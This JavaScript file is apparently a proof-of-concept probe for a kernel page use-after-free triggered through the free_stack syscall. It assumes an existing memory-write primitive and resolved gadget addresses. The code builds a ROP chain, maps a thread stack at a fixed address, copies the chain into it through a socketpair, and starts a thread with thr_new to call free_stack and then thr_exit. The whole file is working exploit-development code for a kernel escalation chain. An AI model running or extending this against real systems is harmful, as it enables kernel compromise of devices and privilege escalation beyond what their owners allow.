// free_stack page-UAF, first safe test.
// mmap a 0x40000 stack (MAP_PREFAULT_READ), copy a ROP chain to its top via a
// socketpair, start a thread whose rsp is in the mmap, call free_stack(0x26c),
// then thr_exit. The main thread checks the mapping afterwards.
const MAP_ADDR = 0x4000000000;
const MAP_LEN  = 0x42000;
const STACK_SZ = 0x40000;
const CHAIN_ADDR = MAP_ADDR + STACK_SZ;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const S = (rva) => b + rva;
  const w = (a, v) => write64(a, v);
  const m = (n) => { const p = malloc(n); for (let i = 0; i < n; i++) write8(p + i, 0); return p; };

  // Thread chain, copied to CHAIN_ADDR.
  const chain = m(0x100);
  let ci = 0;
  const e = (x) => { w(chain + ci * 8, x); ci++; };
  const pr = (g, x) => { e(g); e(x); };
  pr(t.pop_rax, 0x26c);
  pr(t.pop_rdi, 0); pr(t.pop_rsi, 0); pr(t.pop_rdx, 0);
  pr(t.pop_rcx, 0); pr(t.pop_r8, 0); pr(t.pop_r9, 0);
  e(t.syscall_wrapper);
  e(S(0x1b6d0)); // thr_exit stub: never returns
  const chain_len = ci * 8;

  const sv = m(8);
  const p = m(0x68);
  const tl = m(0x40), ct = m(8), pt = m(8), ts = m(0x10);
  w(ts, 0); w(ts + 8, 50000000);
  w(p + 0x00, t.pop_rax);   // start_func: consume sentinel, ret to chain
  w(p + 0x08, 0);
  w(p + 0x10, MAP_ADDR);
  w(p + 0x18, STACK_SZ);
  w(p + 0x20, tl); w(p + 0x28, 0);
  w(p + 0x30, ct); w(p + 0x38, pt);

  globalThis.PROBE_OUTPUTS = [
    { tag: 'sv', addr: sv, length: 8 },
    { tag: 'chainmap', addr: CHAIN_ADDR, length: 0x40 },
    { tag: 'map0', addr: MAP_ADDR, length: 0x40 },
    { tag: 'ctid', addr: ct, length: 8 },
  ];

  return [
    { address: S(0x1cb00), args: [1, 1, 0, sv], tag: 'socketpair' }, // fds -> sv
    { address: S(0x1d450), args: [MAP_ADDR, MAP_LEN, 3, 0x41012, -1, 0], tag: 'mmap' },
    { address: S(0x1b830), args: [5, chain, chain_len], tag: 'write_chain' },
    { address: S(0x1b8d0), args: [8, CHAIN_ADDR, chain_len], tag: 'read_chain' },
    { address: S(0x1d470), args: [p, 0x68], tag: 'thr_new' },
    { address: S(0x1d150), args: [ts, 0], tag: 'sleep_50ms' },
    { address: S(0x1cb80), args: [MAP_ADDR, 0x1000, 3], tag: 'mprot_map' },
    { address: S(0x1cb80), args: [CHAIN_ADDR, 0x1000, 3], tag: 'mprot_chain' },
    { rax: 0x14, address: t.syscall_wrapper, args: [], tag: 'getpid_ctl' },
  ];
}
